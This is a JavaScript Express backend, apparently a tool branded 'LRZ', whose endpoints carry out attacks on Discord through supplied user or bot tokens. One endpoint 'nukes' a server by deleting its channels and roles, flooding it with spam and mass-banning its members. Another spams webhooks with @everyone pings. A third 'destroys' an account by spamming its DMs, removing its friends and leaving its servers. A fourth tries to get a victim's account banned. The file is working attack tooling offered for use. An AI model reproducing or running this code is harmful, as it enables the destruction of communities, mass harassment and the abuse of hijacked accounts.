const express = require('express');
const cors = require('cors');
const axios = require('axios');

const app = express();
app.use(cors());
app.use(express.json({ limit: '10mb' }));

const BASE_URL = 'https://discord.com/api/v10';
const sleep = (ms) => new Promise(r => setTimeout(r, ms));
const chunk = (arr, size) => arr.length ? [arr.slice(0, size), ...chunk(arr.slice(size), size)] : [];
const rnd = (a, b) => Math.floor(Math.random() * (b - a + 1)) + a;
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36';

let spamState = { active: false, sent: 0 };

// ------------------------------------------------------------
// NUKE
// ------------------------------------------------------------
app.post('/api/nuke', async (req, res) => {
    const { token, guildId, channelCount, messagesPerChannel, message, serverName, serverDescription, roles, massKick, massBan, deleteRoles } = req.body || {};
    if (!token || !guildId) return res.status(400).json({ success: false, error: 'token & guildId required' });

    const headers = { Authorization: token, 'User-Agent': UA };

    try {
        const channelsRes = await axios.get(`${BASE_URL}/guilds/${guildId}/channels`, { headers }).catch(() => ({ data: [] }));
        for (const c of chunk(channelsRes.data, 5)) {
            await Promise.all(c.map(ch => axios.delete(`${BASE_URL}/channels/${ch.id}`, { headers }).catch(() => {})));
            await sleep(250);
        }

        let createdChannels = [];
        if (channelCount > 0) {
            const createPromises = [];
            for (let i = 1; i <= channelCount; i++) {
                createPromises.push(axios.post(`${BASE_URL}/guilds/${guildId}/channels`, { name: `lrz-nuked-${i}`, type: 0 }, { headers }).catch(() => null));
                if (i % 5 === 0) { await Promise.all(createPromises.splice(0)); await sleep(300); }
            }
            createdChannels = (await Promise.all(createPromises)).filter(c => c && c.data).map(c => c.data);
        }

        if (messagesPerChannel > 0 && message && createdChannels.length) {
            const msgPromises = [];
            for (const ch of createdChannels) {
                for (let i = 0; i < messagesPerChannel; i++) {
                    msgPromises.push(axios.post(`${BASE_URL}/channels/${ch.id}/messages`, { content: message }, { headers }).catch(() => {}));
                }
            }
            for (const g of chunk(msgPromises, 15)) { await Promise.all(g); await sleep(1000); }
        }

        if (deleteRoles) {
            const rolesRes = await axios.get(`${BASE_URL}/guilds/${guildId}/roles`, { headers }).catch(() => ({ data: [] }));
            for (const r of rolesRes.data) {
                if (r.name !== '@everyone' && !r.managed) {
                    await axios.delete(`${BASE_URL}/guilds/${guildId}/roles/${r.id}`, { headers }).catch(() => {});
                    await sleep(200);
                }
            }
        }

        if (Array.isArray(roles) && roles.length) {
            for (const roleName of roles) {
                if (roleName && roleName.trim()) {
                    await axios.post(`${BASE_URL}/guilds/${guildId}/roles`, { name: roleName.trim(), color: 0xff0033, hoist: true }, { headers }).catch(() => {});
                    await sleep(200);
                }
            }
        }

        const patchData = {};
        if (serverName) patchData.name = serverName;
        if (serverDescription) patchData.description = serverDescription;
        if (Object.keys(patchData).length) await axios.patch(`${BASE_URL}/guilds/${guildId}`, patchData, { headers }).catch(() => {});

        if (massKick || massBan) {
            let members = [], after = '0';
            while (true) {
                const r = await axios.get(`${BASE_URL}/guilds/${guildId}/members?limit=1000&after=${after}`, { headers }).catch(() => ({ data: [] }));
                if (!r.data.length) break;
                members = members.concat(r.data);
                after = r.data[r.data.length - 1].user.id;
                if (r.data.length < 1000) break;
                await sleep(500);
            }
            for (const batch of chunk(members, 3)) {
                await Promise.all(batch.map(member => {
                    if (massBan) return axios.put(`${BASE_URL}/guilds/${guildId}/bans/${member.user.id}`, { delete_message_days: 7 }, { headers }).catch(() => {});
                    return axios.delete(`${BASE_URL}/guilds/${guildId}/members/${member.user.id}`, { headers }).catch(() => {});
                }));
                await sleep(1000);
            }
        }

        res.json({ success: true, message: 'NUKE EXECUTED SUCCESSFULLY.' });
    } catch (error) {
        res.status(500).json({ success: false, error: error.response ? error.response.data : error.message });
    }
});

// ------------------------------------------------------------
// SPAM
// ------------------------------------------------------------
app.post('/api/spam/start', async (req, res) => {
    const { url, name, avatar, message, amount, pingEveryone, pingHere } = req.body || {};
    if (!url || !amount) return res.status(400).json({ error: 'url & amount required' });
    if (spamState.active) return res.status(400).json({ error: 'Spam is already active.' });

    spamState = { active: true, sent: 0 };
    res.json({ success: true, message: 'Spam started.' });

    (async () => {
        let content = message || '';
        if (pingEveryone) content = '@everyone ' + content;
        if (pingHere) content = '@here ' + content;

        const LIMIT = 15;
        while (spamState.active && spamState.sent < amount) {
            const batch = [];
            for (let i = 0; i < LIMIT && spamState.sent + i < amount; i++) {
                batch.push(
                    axios.post(url + '?wait=true', {
                        username: name || 'LRZ', avatar_url: avatar || undefined, content, allowed_mentions: { parse: ['everyone', 'roles', 'users'] }
                    }).then(() => { spamState.sent++; })
                      .catch((e) => {
                          if (e.response && e.response.status === 429) {
                              const wait = (e.response.data.retry_after || 0.5) * 1000;
                              return sleep(wait).then(() => axios.post(url + '?wait=true', {
                                  username: name || 'LRZ', avatar_url: avatar || undefined, content, allowed_mentions: { parse: ['everyone', 'roles', 'users'] }
                              }).then(() => { spamState.sent++; }).catch(() => {}));
                          }
                          spamState.sent++;
                      })
                );
            }
            await Promise.allSettled(batch);
            await sleep(150);
        }
        spamState.active = false;
    })();
});

app.post('/api/spam/stop', (req, res) => {
    if (!spamState.active) return res.status(400).json({ error: 'Spam is not active.' });
    spamState.active = false;
    res.json({ success: true, message: 'Spam stopped.' });
});

// ------------------------------------------------------------
// ACCOUNT DESTRUCTION
// ------------------------------------------------------------
app.post('/api/account-destruction', async (req, res) => {
    const { token, actions, message } = req.body || {};
    if (!token) return res.status(400).json({ success: false, error: 'token required' });

    const acts = { spamDMs: actions?.spamDMs ?? true, deleteFriends: actions?.deleteFriends ?? true, leaveServers: actions?.leaveServers ?? true, closeDMs: actions?.closeDMs ?? false };
    const headers = { Authorization: token, 'Content-Type': 'application/json', 'User-Agent': UA };
    const stats = { dms_spammed: 0, friends_removed: 0, servers_left: 0, dms_closed: 0 };
    const logs = [];

    try {
        const me = await axios.get(`${BASE_URL}/users/@me`, { headers }).catch(e => e.response);
        if (!me || me.status !== 200) return res.status(401).json({ success: false, error: 'invalid token' });
        logs.push(`destruction: ${me.data.username}`);

        if (acts.spamDMs && message) {
            const dms = await axios.get(`${BASE_URL}/users/@me/channels`, { headers }).catch(() => null);
            if (dms && dms.status === 200) {
                for (const dm of dms.data) {
                    if (dm.type !== 1 && dm.type !== 3) continue;
                    const r = await axios.post(`${BASE_URL}/channels/${dm.id}/messages`, { content: message }, { headers }).catch(() => null);
                    if (r && (r.status === 200 || r.status === 201)) stats.dms_spammed++;
                    await sleep(rnd(800, 1400));
                }
            }
            logs.push(`dms spammed: ${stats.dms_spammed}`);
        }

        if (acts.deleteFriends) {
            const rels = await axios.get(`${BASE_URL}/users/@me/relationships`, { headers }).catch(() => null);
            if (rels && rels.status === 200) {
                for (const rel of rels.data) {
                    if (rel.type === 1) {
                        const r = await axios.delete(`${BASE_URL}/users/@me/relationships/${rel.id}`, { headers }).catch(() => null);
                        if (r && (r.status === 200 || r.status === 204)) stats.friends_removed++;
                        await sleep(450);
                    }
                }
            }
            logs.push(`friends removed: ${stats.friends_removed}`);
        }

        if (acts.leaveServers) {
            const guilds = await axios.get(`${BASE_URL}/users/@me/guilds`, { headers }).catch(() => null);
            if (guilds && guilds.status === 200) {
                for (const g of guilds.data) {
                    if (g.owner) continue;
                    const r = await axios.delete(`${BASE_URL}/users/@me/guilds/${g.id}`, { headers }).catch(() => null);
                    if (r && (r.status === 200 || r.status === 204)) { stats.servers_left++; logs.push(`left: ${g.name || g.id}`); }
                    await sleep(550);
                }
            }
            logs.push(`servers left: ${stats.servers_left}`);
        }

        if (acts.closeDMs) {
            const dms = await axios.get(`${BASE_URL}/users/@me/channels`, { headers }).catch(() => null);
            if (dms && dms.status === 200) {
                for (const dm of dms.data) {
                    if (dm.type !== 1 && dm.type !== 3) continue;
                    const r = await axios.delete(`${BASE_URL}/channels/${dm.id}`, { headers }).catch(() => null);
                    if (r && (r.status === 200 || r.status === 204)) stats.dms_closed++;
                    await sleep(400);
                }
            }
            logs.push(`dms closed: ${stats.dms_closed}`);
        }

        res.json({ success: true, stats, logs });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message });
    }
});

// ------------------------------------------------------------
// TOKEN BAN
// ------------------------------------------------------------
app.post('/api/token-ban', async (req, res) => {
    const { userToken, botToken } = req.body || {};
    if (!userToken || !botToken) return res.status(400).json({ success: false, error: 'userToken & botToken required' });

    const userH = { Authorization: userToken, 'Content-Type': 'application/json', 'User-Agent': UA };
    const botH = { Authorization: `Bot ${botToken}`, 'Content-Type': 'application/json', 'User-Agent': UA };
    const steps = [];

    try {
        const me = await axios.get(`${BASE_URL}/users/@me`, { headers: userH }).catch(e => e.response);
        if (!me || me.status !== 200) return res.status(401).json({ success: false, error: 'invalid user token' });
        steps.push(`victim: ${me.data.username} (${me.data.id})`);

        const botMe = await axios.get(`${BASE_URL}/users/@me`, { headers: botH }).catch(e => e.response);
        if (!botMe || botMe.status !== 200) return res.status(401).json({ success: false, error: 'invalid bot token' });
        steps.push(`bot: ${botMe.data.username}`);

        const create = await axios.post(`${BASE_URL}/guilds`, { name: `Ban-${rnd(1000, 9999)}` }, { headers: botH }).catch(e => e.response);
        if (!create || (create.status !== 200 && create.status !== 201)) return res.status(500).json({ success: false, error: 'guild create failed', steps });
        const guildId = create.data.id;
        steps.push(`guild created: ${guildId}`);
        await sleep(500);

        const chRes = await axios.get(`${BASE_URL}/guilds/${guildId}/channels`, { headers: botH }).catch(() => null);
        let channelId = (chRes && chRes.data && chRes.data[0]) ? chRes.data[0].id : null;
        if (!channelId) {
            const ch = await axios.post(`${BASE_URL}/guilds/${guildId}/channels`, { name: 'general', type: 0 }, { headers: botH }).catch(() => null);
            if (!ch || !ch.data) return res.status(500).json({ success: false, error: 'channel create failed', steps });
            channelId = ch.data.id;
        }

        const inv = await axios.post(`${BASE_URL}/channels/${channelId}/invites`, { max_age: 0, max_uses: 0, unique: true }, { headers: botH }).catch(e => e.response);
        if (!inv || !inv.data || !inv.data.code) return res.status(500).json({ success: false, error: 'invite create failed', steps });
        const inviteCode = inv.data.code;
        steps.push(`invite: ${inviteCode}`);

        const join = await axios.post(`${BASE_URL}/invites/${inviteCode}`, {}, { headers: userH }).catch(e => e.response);
        steps.push(`join status: ${join ? join.status : 'no-response'}`);
        if (join && (join.status === 200 || join.status === 204)) steps.push('joined via API — Discord will flag & ban');
        else steps.push(`join failed: ${join && join.data ? JSON.stringify(join.data).slice(0, 200) : 'unknown'}`);

        res.json({ success: true, steps, guildId, invite: inviteCode });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message, steps });
    }
});

// ------------------------------------------------------------
// COPY SERVER
// ------------------------------------------------------------
app.post('/api/copy', async (req, res) => {
    const { token, sourceId, targetId, options } = req.body || {};
    if (!token || !sourceId || !targetId) return res.status(400).json({ success: false, error: 'token, sourceId, targetId required' });

    const opts = { roles: options?.roles ?? true, channels: options?.channels ?? true, settings: options?.settings ?? true };
    const headers = { Authorization: token, 'Content-Type': 'application/json', 'User-Agent': UA };
    const logs = [];
    const roleMap = {};

    try {
        const src = await axios.get(`${BASE_URL}/guilds/${sourceId}`, { headers }).catch(e => e.response);
        if (!src || src.status !== 200) return res.status(404).json({ success: false, error: 'source guild not found', logs });
        logs.push(`Source: ${src.data.name}`);

        if (opts.roles) {
            logs.push('Copying roles...');
            const rolesRes = await axios.get(`${BASE_URL}/guilds/${sourceId}/roles`, { headers }).catch(() => ({ data: [] }));
            const srcRoles = rolesRes.data.filter(r => r.name !== '@everyone' && !r.managed).sort((a, b) => b.position - a.position);

            for (const role of srcRoles) {
                const payload = { name: role.name, permissions: String(role.permissions || '0'), color: role.color || 0, hoist: role.hoist || false, mentionable: role.mentionable || false };
                const nr = await axios.post(`${BASE_URL}/guilds/${targetId}/roles`, payload, { headers }).catch(() => null);
                if (nr && nr.data) { roleMap[role.id] = nr.data.id; logs.push(`  + role: ${role.name}`); }
                await sleep(500);
            }

            const tgtRolesRes = await axios.get(`${BASE_URL}/guilds/${targetId}/roles`, { headers }).catch(() => ({ data: [] }));
            const srcEveryone = rolesRes.data.find(r => r.name === '@everyone');
            const tgtEveryone = tgtRolesRes.data.find(r => r.name === '@everyone');
            if (srcEveryone && tgtEveryone) roleMap[srcEveryone.id] = tgtEveryone.id;
        }

        if (opts.channels) {
            logs.push('Copying channels...');
            const chRes = await axios.get(`${BASE_URL}/guilds/${sourceId}/channels`, { headers }).catch(() => ({ data: [] }));
            const srcChannels = chRes.data.sort((a, b) => (a.position || 0) - (b.position || 0));
            const catMap = {};

            for (const ch of srcChannels.filter(c => c.type === 4)) {
                const payload = { name: ch.name, type: 4, position: ch.position || 0 };
                if (ch.permission_overwrites && ch.permission_overwrites.length) {
                    payload.permission_overwrites = ch.permission_overwrites.map(ow => {
                        const newId = roleMap[ow.id];
                        return newId ? { id: newId, type: ow.type, allow: String(ow.allow || '0'), deny: String(ow.deny || '0') } : null;
                    }).filter(Boolean);
                }
                const nc = await axios.post(`${BASE_URL}/guilds/${targetId}/channels`, payload, { headers }).catch(() => null);
                if (nc && nc.data) { catMap[ch.id] = nc.data.id; logs.push(`  + category: ${ch.name}`); }
                await sleep(450);
            }

            for (const ch of srcChannels.filter(c => c.type !== 4)) {
                const payload = { name: ch.name, type: ch.type, topic: ch.topic, nsfw: ch.nsfw || false, rate_limit_per_user: ch.rate_limit_per_user || 0, position: ch.position || 0 };
                if (ch.bitrate) payload.bitrate = ch.bitrate;
                if (ch.user_limit !== undefined && ch.user_limit !== null) payload.user_limit = ch.user_limit;
                if (ch.parent_id && catMap[ch.parent_id]) payload.parent_id = catMap[ch.parent_id];
                if (ch.permission_overwrites && ch.permission_overwrites.length) {
                    payload.permission_overwrites = ch.permission_overwrites.map(ow => {
                        const newId = roleMap[ow.id];
                        return newId ? { id: newId, type: ow.type, allow: String(ow.allow || '0'), deny: String(ow.deny || '0') } : null;
                    }).filter(Boolean);
                }
                const nc = await axios.post(`${BASE_URL}/guilds/${targetId}/channels`, payload, { headers }).catch(() => null);
                if (nc && nc.data) logs.push(`  + channel: ${ch.name}`);
                await sleep(450);
            }
        }

        if (opts.settings) {
            logs.push('Skipped advanced settings (icon/description) — requires higher perms.');
        }

        res.json({ success: true, logs });
    } catch (err) {
        res.status(500).json({ success: false, error: err.message, logs });
    }
});

// Vercel requires dynamic port or fallback to 3000 for local run
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`LRZ BACKEND RUNNING ON PORT ${PORT}`));
